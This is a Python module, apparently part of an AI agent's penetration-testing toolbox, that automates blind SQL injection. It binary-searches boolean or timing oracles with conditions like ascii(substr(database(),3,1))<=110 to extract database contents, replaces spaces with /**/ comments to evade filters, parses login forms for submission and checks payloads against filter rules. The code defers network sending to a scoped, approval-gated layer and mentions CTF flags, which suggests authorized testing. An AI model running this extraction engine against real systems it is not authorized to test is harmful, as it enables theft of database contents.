"""Jinni 武器库：盲注抽取 / 表单解析 / 载荷约束校验。

设计边界（与 FreeAgentToolbox 的硬约束保持一致）：

1. 本模块**不发网络请求**。所有出站动作由 ``FreeAgentToolbox`` 通过
   ``_send_http_via_egress`` 执行，从而保住 Scope 校验、CAS 落盘、
   evidence_id、预算记账、Cookie Jar 会话隔离与审批链。
2. 返回值一律可 JSON 序列化，交由上层 ``_scan`` + ``_envelope`` 包装。
3. 纯函数尽量无副作用，便于单测直接覆盖。

三类武器：

- :class:`BlindExtractor` —— 布尔/时间 oracle 的二分抽取（把 300 发手工 POST 变成一次调用）；
- :func:`parse_forms` —— 把登录页表单解析成可直接提交的结构（含隐藏字段）；
- :func:`lint_payload` / :func:`lint_many` —— 载荷在发出去之前先本地判死。
"""

from __future__ import annotations

import re
from collections.abc import Callable, Iterable
from dataclasses import dataclass
from html.parser import HTMLParser
from typing import Any

PROBE_PLACEHOLDER = "{{probe}}"
_DEFAULT_CHARSET: tuple[int, int] = (32, 126)
_MAX_LISTED_VIOLATIONS = 8


class ArsenalError(ValueError):
    """武器库参数非法（上层转 INVALID_ARGS）。"""


class BlindBudgetExhausted(RuntimeError):
    """盲注途中预算耗尽；已抽取部分由调用方保留。"""


class BlindBlocked(RuntimeError):
    """盲注途中被网关策略拦截（写审批 / 凭据缺失 / Scope 等）。"""


# --------------------------------------------------------------------------- #
# 表单解析
# --------------------------------------------------------------------------- #


@dataclass(frozen=True)
class FormField:
    """单个表单字段（含隐藏字段与默认值）。"""

    name: str
    value: str = ""
    kind: str = "text"
    required: bool = False

    def to_dict(self) -> dict[str, Any]:
        return {
            "name": self.name,
            "value": self.value,
            "kind": self.kind,
            "required": self.required,
        }


@dataclass(frozen=True)
class FormSpec:
    """一个可提交的表单。"""

    action: str
    method: str
    enctype: str
    fields: tuple[FormField, ...]

    def defaults(self) -> dict[str, str]:
        """可直接作为提交底稿的默认值（含隐藏字段，跳过按钮类）。"""
        skip = {"submit", "button", "reset", "image", "file"}
        return {f.name: f.value for f in self.fields if f.kind not in skip}

    def to_dict(self) -> dict[str, Any]:
        return {
            "action": self.action,
            "method": self.method,
            "enctype": self.enctype,
            "fields": [f.to_dict() for f in self.fields],
            "defaults": self.defaults(),
        }


class _FormCollector(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms: list[dict[str, Any]] = []
        self._cur: dict[str, Any] | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "form":
            self._cur = {
                "action": a.get("action", ""),
                "method": (a.get("method") or "get").lower(),
                "enctype": a.get("enctype", ""),
                "fields": [],
            }
            self.forms.append(self._cur)
            return
        if self._cur is None:
            return
        if tag in ("input", "textarea", "select"):
            name = a.get("name")
            if not name:
                return
            kind = (a.get("type") or ("textarea" if tag == "textarea" else tag)).lower()
            value = a.get("value", "")
            if tag == "select":
                value = ""
            self._cur["fields"].append(
                {
                    "name": name,
                    "value": value,
                    "kind": kind,
                    "required": "required" in a,
                }
            )

    def handle_endtag(self, tag: str) -> None:
        if tag == "form":
            self._cur = None


def parse_forms(html: str, *, limit: int = 10) -> list[FormSpec]:
    """从 HTML 中解析出表单列表（默认最多 10 个）。"""
    if not isinstance(html, str):
        raise ArsenalError("html 必须是字符串")
    collector = _FormCollector()
    collector.feed(html)
    collector.close()
    out: list[FormSpec] = []
    for raw in collector.forms[: max(1, limit)]:
        fields = tuple(
            FormField(
                name=str(f["name"]),
                value=str(f["value"]),
                kind=str(f["kind"]),
                required=bool(f["required"]),
            )
            for f in raw["fields"]
        )
        out.append(
            FormSpec(
                action=str(raw["action"]),
                method=str(raw["method"]),
                enctype=str(raw["enctype"]),
                fields=fields,
            )
        )
    return out


def merge_form_fields(form: FormSpec, overrides: dict[str, Any]) -> dict[str, str]:
    """把调用方字段覆盖到表单默认值上（保留隐藏字段）。"""
    merged = form.defaults()
    for key, value in (overrides or {}).items():
        name = str(key)
        if name.startswith("__"):
            raise ArsenalError(f"字段名不得以双下划线开头: {name!r}")
        merged[name] = "" if value is None else str(value)
    return merged


# --------------------------------------------------------------------------- #
# oracle 判定
# --------------------------------------------------------------------------- #


_ORACLE_KINDS = ("boolean_status", "boolean_body", "time_delta")


@dataclass(frozen=True)
class OracleSpec:
    """把"一次响应"翻译成 True/False 的判据。"""

    kind: str = "boolean_status"
    true_status: tuple[int, ...] = (302,)
    true_body_regex: str | None = None
    time_threshold_ms: int = 1500

    @classmethod
    def from_args(cls, raw: Any) -> OracleSpec:
        if raw is None:
            return cls()
        if not isinstance(raw, dict):
            raise ArsenalError("oracle 必须是对象")
        kind = str(raw.get("kind") or "boolean_status").strip().lower()
        if kind not in _ORACLE_KINDS:
            raise ArsenalError(f"oracle.kind 必须是 {_ORACLE_KINDS} 之一，收到 {kind!r}")
        statuses: list[int] = []
        raw_status = raw.get("true_status")
        if raw_status is not None:
            if not isinstance(raw_status, (list, tuple)) or not raw_status:
                raise ArsenalError("oracle.true_status 必须是非空整数数组")
            for item in raw_status:
                try:
                    statuses.append(int(item))
                except (TypeError, ValueError) as exc:
                    raise ArsenalError(f"oracle.true_status 含非整数: {item!r}") from exc
        regex = raw.get("true_body_regex")
        if regex is not None:
            regex = str(regex)
            try:
                re.compile(regex)
            except re.error as exc:
                raise ArsenalError(f"oracle.true_body_regex 不是合法正则: {exc}") from exc
        threshold = int(raw.get("time_threshold_ms") or 1500)
        if threshold <= 0:
            raise ArsenalError("oracle.time_threshold_ms 必须为正")
        if kind == "boolean_body" and not regex:
            raise ArsenalError("oracle.kind=boolean_body 时必须提供 true_body_regex")
        return cls(
            kind=kind,
            true_status=tuple(statuses) or (302,),
            true_body_regex=regex,
            time_threshold_ms=threshold,
        )

    def to_dict(self) -> dict[str, Any]:
        return {
            "kind": self.kind,
            "true_status": list(self.true_status),
            "true_body_regex": self.true_body_regex,
            "time_threshold_ms": self.time_threshold_ms,
        }

    def matches(self, *, status: int | None, body_text: str, elapsed_ms: int) -> bool:
        if self.kind == "boolean_status":
            return status in self.true_status
        if self.kind == "boolean_body":
            pattern = self.true_body_regex or ""
            return re.search(pattern, body_text or "", re.IGNORECASE | re.DOTALL) is not None
        return int(elapsed_ms or 0) >= self.time_threshold_ms


# --------------------------------------------------------------------------- #
# 载荷模板与约束
# --------------------------------------------------------------------------- #


def render_probe(template: str, probe: str) -> str:
    """把布尔表达式填进 ``{{probe}}`` 占位符。"""
    tpl = str(template or "")
    if PROBE_PLACEHOLDER not in tpl:
        raise ArsenalError(f"inject.template 必须包含占位符 {PROBE_PLACEHOLDER}")
    return tpl.replace(PROBE_PLACEHOLDER, str(probe), 1)


def escape_spaces(expression: str, token: str = "/**/") -> str:
    """把表达式里的空白替换成注释符（应对后端剥离空格的过滤）。"""
    return re.sub(r"\s+", token, str(expression or "").strip())


def lint_payload(candidate: str, constraints: dict[str, Any] | None = None) -> dict[str, Any]:
    """按约束校验单条载荷，返回是否可用 + 具体违规位置。"""
    text = "" if candidate is None else str(candidate)
    c = constraints or {}
    violations: list[dict[str, Any]] = []

    def _add(rule: str, detail: str, **extra: Any) -> None:
        if len(violations) < _MAX_LISTED_VIOLATIONS:
            violations.append({"rule": rule, "detail": detail, **extra})

    max_length = c.get("max_length")
    if max_length is not None and len(text) > int(max_length):
        _add("max_length", f"长度 {len(text)} 超过上限 {int(max_length)}", actual=len(text))
    min_length = c.get("min_length")
    if min_length is not None and len(text) < int(min_length):
        _add("min_length", f"长度 {len(text)} 低于下限 {int(min_length)}", actual=len(text))

    forbidden = c.get("forbidden_regex")
    if forbidden:
        try:
            pattern = re.compile(str(forbidden))
        except re.error as exc:
            raise ArsenalError(f"constraints.forbidden_regex 非法: {exc}") from exc
        for match in pattern.finditer(text):
            _add(
                "forbidden_regex",
                f"命中禁止字符 {match.group(0)!r}",
                index=match.start(),
                match=match.group(0),
            )

    required = c.get("required_regex")
    if required:
        try:
            pattern = re.compile(str(required))
        except re.error as exc:
            raise ArsenalError(f"constraints.required_regex 非法: {exc}") from exc
        if pattern.search(text) is None:
            _add("required_regex", f"缺少必需模式 {required!r}")

    allowed = c.get("allowed_chars_regex")
    if allowed:
        try:
            pattern = re.compile(str(allowed))
        except re.error as exc:
            raise ArsenalError(f"constraints.allowed_chars_regex 非法: {exc}") from exc
        for index, ch in enumerate(text):
            if pattern.fullmatch(ch) is None:
                _add("allowed_chars_regex", f"字符 {ch!r} 不在允许集合内", index=index, match=ch)

    return {
        "payload": text,
        "length": len(text),
        "ok": not violations,
        "violations": violations,
        "truncated_violations": len(violations) >= _MAX_LISTED_VIOLATIONS,
    }


def lint_many(
    candidates: Iterable[str],
    constraints: dict[str, Any] | None = None,
    *,
    limit: int = 50,
) -> dict[str, Any]:
    """批量校验，直接给出可用清单与不可用清单。"""
    items = list(candidates)[: max(1, int(limit))]
    results = [lint_payload(item, constraints) for item in items]
    return {
        "checked": len(results),
        "passing": [r["payload"] for r in results if r["ok"]],
        "failing": [r for r in results if not r["ok"]],
        "results": results,
    }


# --------------------------------------------------------------------------- #
# 盲注抽取
# --------------------------------------------------------------------------- #


class BlindExtractor:
    """把"一个布尔 oracle"变成"任意 SQL 表达式的值"。

    调用方注入的 ``ask`` 接收一个**布尔条件表达式**，返回 True/False。
    典型生成的条件形如::

        length(database())<=13
        ascii(substr(database(),3,1))<=110

    抽取是逐字符二分，每个字符最多 ``ceil(log2(charset))`` 次请求。
    """

    def __init__(
        self,
        ask: Callable[[str], bool],
        *,
        charset: tuple[int, int] = _DEFAULT_CHARSET,
        max_requests: int = 120,
        space_token: str | None = None,
    ) -> None:
        if charset[0] >= charset[1]:
            raise ArsenalError("charset 下限必须小于上限")
        if max_requests <= 0:
            raise ArsenalError("max_requests 必须为正")
        self._ask = ask
        self._charset = charset
        self._max_requests = int(max_requests)
        self._space_token = space_token
        self.requests_used = 0

    # -- 内部 ---------------------------------------------------------------
    def _cond(self, expression: str) -> bool:
        if self.requests_used >= self._max_requests:
            raise BlindBudgetExhausted("max_requests 已达上限")
        self.requests_used += 1
        probe = escape_spaces(expression, self._space_token) if self._space_token else expression
        return bool(self._ask(probe))

    def _bisect(self, build: Callable[[int], str], low: int, high: int) -> int:
        while low < high:
            mid = (low + high) // 2
            if self._cond(build(mid)):
                high = mid
            else:
                low = mid + 1
        return low

    # -- 对外 ---------------------------------------------------------------
    def extract(
        self,
        expression: str,
        *,
        label: str = "",
        max_len: int = 64,
        start_pos: int = 1,
        known_length: int | None = None,
    ) -> dict[str, Any]:
        """抽取 ``select <expression>`` 的字符串值。

        支持断点续抽：预算耗尽时返回 ``next_offset``，调用方带上
        ``start_pos`` / ``known_length`` 再调一次即可接着抽，
        避免"38 字符 flag × 7 次/字符 > 单次请求预算"的死局。
        """
        expr = str(expression or "").strip()
        if not expr:
            raise ArsenalError("expression 不能为空")
        tag = label or expr
        pos_start = max(1, int(start_pos))
        chars: list[str] = []
        length = int(known_length) if known_length is not None else 0
        try:
            if known_length is None:
                length = self._bisect(lambda m: f"length({expr})<={m}", 0, max(1, int(max_len)))
            for pos in range(pos_start, length + 1):
                def _char_cond(m: int, p: int = pos) -> str:
                    return f"ascii(substr({expr},{p},1))<={m}"

                code = self._bisect(
                    _char_cond,
                    self._charset[0],
                    self._charset[1],
                )
                chars.append(chr(code))
        except BlindBudgetExhausted:
            done = pos_start + len(chars) - 1
            return {
                "label": tag,
                "expression": expr,
                "value": "".join(chars),
                "offset": pos_start,
                "length": length,
                "next_offset": done + 1 if done < length else None,
                "complete": False,
                "stopped_reason": "BUDGET_EXHAUSTED",
                "requests_used": self.requests_used,
            }
        return {
            "label": tag,
            "expression": expr,
            "value": "".join(chars),
            "offset": pos_start,
            "length": length,
            "next_offset": None,
            "complete": True,
            "requests_used": self.requests_used,
        }

    def verify(self, expression: str, expected: str) -> dict[str, Any]:
        """用一次等值比较复核抽取结果（``select <expr> = '<expected>'``）。"""
        escaped = str(expected).replace("'", "''")
        ok = self._cond(f"({expression})='{escaped}'")
        return {
            "expression": expression,
            "expected": expected,
            "matched": ok,
            "requests_used": self.requests_used,
        }
